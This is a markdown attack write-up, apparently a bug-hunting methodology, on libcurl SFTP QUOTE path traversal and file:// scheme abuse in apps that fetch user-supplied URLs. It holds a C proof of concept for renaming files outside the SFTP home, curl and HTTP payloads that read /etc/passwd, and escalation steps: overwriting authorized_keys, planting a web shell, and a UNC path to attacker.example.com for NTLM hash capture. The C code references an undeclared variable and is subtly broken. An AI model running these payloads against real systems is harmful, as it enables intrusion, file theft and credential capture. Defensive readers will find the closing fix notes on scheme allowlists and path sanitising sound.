# libcurl SFTP Path Traversal and file:// Scheme Abuse

## Overview

Two traversal techniques when apps wrap libcurl without scheme/path restrictions:

1. **SFTP QUOTE command path traversal** — `../` in SFTP QUOTE (rename, rm, mkdir) passed unsanitized → operations outside intended dir
2. **`file://` scheme local file read** — apps accepting user URLs proxied through libcurl without allowlist → read arbitrary local files via `file://`

Real vuln is in apps passing user input to libcurl without restricting schemes/sanitizing paths. libcurl maintainers treat both as **intended**.

Severity: P2–P3.

---

## Indicators of Vulnerability

**SFTP QUOTE traversal:**
- App with file mgmt (upload, rename, move, delete) backed by libcurl SFTP
- User filenames/paths flow into `CURLOPT_POSTQUOTE`/`CURLOPT_PREQUOTE` without sanitization

**`file://` scheme abuse:**
- App accepts URL param + fetches contents server-side (webhook, avatar, doc import, proxy)
- No scheme allowlist — `file://`, `gopher://`, `dict://` accepted with `http://`/`https://`

---

## Technique 1: SFTP QUOTE Path Traversal

`Curl_get_pathname` copies QUOTE path args without stripping `../`. Affected ops: `rename`, `rm`, `mkdir`, `rmdir`, `ln`, `symlink`.

```c
#include <stdio.h>
#include <curl/curl.h>

int main(void) {
    CURL *curl;
    struct curl_slist *quote_list = NULL;

    // Traversal: rename file out of SFTP user's home directory
    const char *malicious_rename =
        "rename file_to_move.txt ../../tmp/attack_target/SUCCESS.txt";

    quote_list = curl_slist_append(quote_list, malicious_rename);
    curl_global_init(CURL_GLOBAL_DEFAULT);
    curl = curl_easy_init();
    if(curl) {
        curl_easy_setopt(curl, CURLOPT_URL, "sftp://target.example.com/");
        curl_easy_setopt(curl, CURLOPT_USERNAME, "testuser");
        curl_easy_setopt(curl, CURLOPT_PASSWORD, "testpass");
        curl_easy_setopt(curl, CURLOPT_POSTQUOTE, quote_list);
        res = curl_easy_perform(curl);
        curl_easy_cleanup(curl);
    }
    curl_slist_free_all(quote_list);
    return 0;
}
```

---

## Technique 2: file:// Scheme via Server-Side URL Fetch

```bash
curl "file:///etc/passwd"
curl "file:///any/dummy/path/../../../../../../etc/passwd"
curl "file:///C:/Windows/win.ini"
# Double-slash bypass:
curl "file:///any//dummy//path//../../../../../../etc/passwd"
```

Server-side fetch via HTTP:
```http
POST /api/import HTTP/1.1
Host: target.example.com
Content-Type: application/json

{"url": "file:///etc/passwd"}
```

```http
HTTP/1.1 200 OK
{"content": "root:x:0:0:root:/root:/bin/bash\n..."}
```

---

## Validation

**SFTP QUOTE:**
- Overwrite `~/.ssh/authorized_keys` with attacker key → SSH RCE
- Overwrite cron/web shell in web root → RCE

**file:// abuse:**
- Response body contains `root:` for `/etc/passwd`
- Windows + UNC (`file:////attacker.example.com/share`) → outbound SMB → NetNTLM hash capture

---

## Key Takeaways

- **libcurl doesn't sanitize SFTP QUOTE paths** — app responsibility. Strip `../` before `CURLOPT_POSTQUOTE`.
- **libcurl honors `file://` by design.** Vuln = apps accepting user URLs without scheme allowlist.
- **Scheme allowlist = correct fix** — explicit allowlist (`http`, `https`), reject others at input validation.
- **Double-slash bypasses naive filters** — sanitizers checking only `../` miss `//`-prefixed paths.
- **Windows `file://` + UNC = NTLM hash capture** — even without reading file, outbound SMB = lateral movement primitive.
